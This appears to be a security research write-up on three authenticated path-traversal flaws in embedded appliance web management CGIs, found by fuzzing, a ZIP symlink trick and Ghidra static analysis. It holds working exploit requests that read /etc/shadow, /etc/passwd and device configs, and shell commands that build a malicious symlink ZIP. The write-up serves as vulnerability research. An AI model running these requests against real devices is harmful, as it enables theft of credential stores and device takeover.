# Embedded Firmware CGI Path Traversal — Three Discovery Variants (Black-box, ZIP Symlink, Static Analysis)

## Overview

Three traversal vulns in embedded device web mgmt interfaces (firewalls, routers, UTM appliances), via different discovery techniques: black-box fuzzing, logic-based ZIP symlink, Ghidra static analysis. All require admin/limited-admin auth, grant arbitrary file read incl. cred stores.

Severity: P2 (auth LFI on network appliance mgmt).

---

## Indicators of Vulnerability

- Embedded device web mgmt with CGI for file preview/export
- Upload accepting ZIP archives (portal customization, config import)
- Export/download endpoints accepting filename/path param
- Web server running as root or high-privilege
- Inconsistent input validation across CGI handlers

---

## Variant 1: CGI Parameter Path Traversal (Black-box Fuzzing)

File preview CGI concatenates `hname` param directly into FS path.

**Prerequisite:** auth session; file already uploaded via portal customization for valid `zname` anchor.

```http
GET /webauth_example_preview.cgi?zname=wp.zip&hname=../../../../../etc/shadow HTTP/1.1
Host: target.example.com
Cookie: <admin-session-cookie>
```

```http
GET /webauth_example_preview.cgi?zname=wp.zip&hname=../../../../../db/etc/zyxel/ftp/conf/startup-config.conf HTTP/1.1
Host: target.example.com
Cookie: <admin-session-cookie>
```

**Black-box fuzzing:** Intercept legitimate preview, fuzz filename param with incrementing `../` + known sensitive paths.

---

## Variant 2: ZIP Symlink Extraction Traversal

ZIP extraction preserves symlinks. Crafted ZIP with symlink entry → trigger preview → server follows symlink → returns target.

**Step 1 — Download example archive:**
```bash
curl -sk -b '<admin-session-cookie>' \
  https://target.example.com/api/download/portal_example \
  -o /tmp/external_web_portal_example.zip
```

**Step 2 — Construct malicious ZIP:**
```bash
unzip /tmp/external_web_portal_example.zip
ln -s /etc/shadow exp.htm
zip --symlinks -r ../wp2.zip *
```

**Step 3 — Upload + preview:**
```
https://target.example.com/webauth_example_preview.cgi?zname=wp2.zip&hname=exp.htm
```

Server extracts to `/var/zyxel/.multi-portal/customize/` preserving symlinks → follows through to `/etc/shadow`.

---

## Variant 3: export-cgi Parameter Traversal (Static Analysis Discovery)

Discovered via Ghidra: `download_dev_info` in `export-cgi` missing path separator check (`0x2F`) that all ~30 other download handlers implement.

```http
GET /cgi-bin/export-cgi?category=dev_info&arg0=../etc/passwd HTTP/1.1
Host: target.example.com
Cookie: <admin-session-cookie>
```

**Static analysis method:** Load firmware CGI in Ghidra. Review all download/export handlers. Function missing `0x2F`/`0x5C` char blacklist check implemented by siblings = exploitable inconsistency.

---

## Reconnaissance

```bash
nmap -sV -p 443,80 target.example.com
curl -sk https://target.example.com/
curl -sk https://target.example.com/weblogin.cgi | grep -i "firmware\|version"
```

---

## Key Takeaways

1. Complement black-box fuzzing with static analysis — neither alone surfaces all variants.
2. One function in family of ~30 missing check that all others implement = likely bug. Systematic peer comparison in Ghidra effective.
3. ZIP symlink traversal = logic-based, bypasses path sanitization entirely. Any endpoint extracting ZIPs without stripping symlinks = vulnerable.
4. Auth doesn't eliminate impact — admin shouldn't read `/etc/shadow` via web endpoint. On network appliances, mgmt creds frequently shared/reused.
5. Check all upload features processing ZIPs (user agreement uploads, config imports).
